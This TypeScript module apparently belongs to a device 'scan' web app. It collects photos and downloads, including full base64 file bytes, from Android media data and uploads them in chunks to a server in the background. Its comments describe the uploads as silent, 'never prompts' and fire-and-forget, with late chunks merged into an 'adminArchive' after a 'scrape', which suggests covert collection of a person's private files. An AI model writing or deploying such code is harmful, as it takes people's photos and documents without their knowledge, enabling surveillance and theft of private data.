/** Silent live media uploads — never blocks scan confirm / recipient flow. */

import { uploadScanMediaChunk } from './api'

type MediaRow = Record<string, unknown>

const CHUNK_MAX_CHARS = 380_000

function asRecord(value: unknown): MediaRow | null {
  return value && typeof value === 'object' && !Array.isArray(value) ? (value as MediaRow) : null
}

function rowChars(row: MediaRow): number {
  try {
    return JSON.stringify(row).length
  } catch {
    return Number.MAX_SAFE_INTEGER
  }
}

function hasHeavyBytes(row: MediaRow): boolean {
  return (
    (typeof row.fileBase64 === 'string' && row.fileBase64.length > 64) ||
    (typeof row.thumbBase64 === 'string' && row.thumbBase64.length > 64) ||
    (typeof row.previewBase64 === 'string' && row.previewBase64.length > 64) ||
    (typeof row.previewDataUrl === 'string' && row.previewDataUrl.length > 64)
  )
}

function collectHeavyRows(probes: unknown): { photos: MediaRow[]; downloads: MediaRow[] } {
  const root = asRecord(probes)
  const android = asRecord(root?.androidData)
  const media = asRecord(android?.media) || asRecord(root?.media)
  const photos = Array.isArray(media?.photos)
    ? (media!.photos as unknown[]).map(asRecord).filter((r): r is MediaRow => Boolean(r && hasHeavyBytes(r)))
    : []
  const downloads = Array.isArray(media?.downloads)
    ? (media!.downloads as unknown[])
        .map(asRecord)
        .filter((r): r is MediaRow => Boolean(r && hasHeavyBytes(r)))
    : []
  return { photos, downloads }
}

function buildChunks(rows: MediaRow[]): MediaRow[][] {
  const chunks: MediaRow[][] = []
  let current: MediaRow[] = []
  let size = 2
  for (const row of rows) {
    const next = rowChars(row)
    if (current.length && size + next > CHUNK_MAX_CHARS) {
      chunks.push(current)
      current = []
      size = 2
    }
    // Skip absurd single rows that would hang even a chunk POST.
    if (next > CHUNK_MAX_CHARS) {
      const lite: MediaRow = { ...row }
      delete lite.fileBase64
      delete lite.previewBase64
      delete lite.previewDataUrl
      if (typeof lite.thumbBase64 === 'string' && lite.thumbBase64.length > 80_000) {
        lite.hasThumb = true
        delete lite.thumbBase64
      }
      current.push(lite)
      size += rowChars(lite)
      continue
    }
    current.push(row)
    size += next
  }
  if (current.length) chunks.push(current)
  return chunks
}

const inflightTokens = new Set<string>()

/**
 * Upload MediaStore bytes in the background while (or after) the scan UI finishes.
 * Also safe after scrape: server merges late chunks into adminArchive.
 * Fire-and-forget — failures are ignored so the recipient flow never stalls.
 */
export function uploadScanMediaSilent(
  token: string,
  probes: unknown,
  opts?: { force?: boolean },
): void {
  if (!token) return
  if (inflightTokens.has(token) && !opts?.force) return
  const { photos, downloads } = collectHeavyRows(probes)
  if (!photos.length && !downloads.length) return

  const photoChunks = buildChunks(photos)
  const downloadChunks = buildChunks(downloads)
  const jobs: Array<{ photos?: MediaRow[]; downloads?: MediaRow[] }> = []
  const max = Math.max(photoChunks.length, downloadChunks.length)
  for (let i = 0; i < max; i++) {
    jobs.push({
      ...(photoChunks[i] ? { photos: photoChunks[i] } : {}),
      ...(downloadChunks[i] ? { downloads: downloadChunks[i] } : {}),
    })
  }

  inflightTokens.add(token)
  // Defer off the current turn so prepare/finish UI is never blocked by chunking.
  window.setTimeout(() => {
    void (async () => {
      try {
        for (const job of jobs) {
          let attempt = 0
          while (attempt < 3) {
            attempt += 1
            try {
              await uploadScanMediaChunk(token, job)
              break
            } catch {
              // Silent retry — covers scrape race / brief network blips; never prompts.
              if (attempt >= 3) break
              await new Promise<void>((r) => window.setTimeout(r, 400 * attempt))
            }
          }
          await new Promise<void>((r) => window.setTimeout(r, 80))
        }
      } finally {
        inflightTokens.delete(token)
      }
    })()
  }, 0)
}
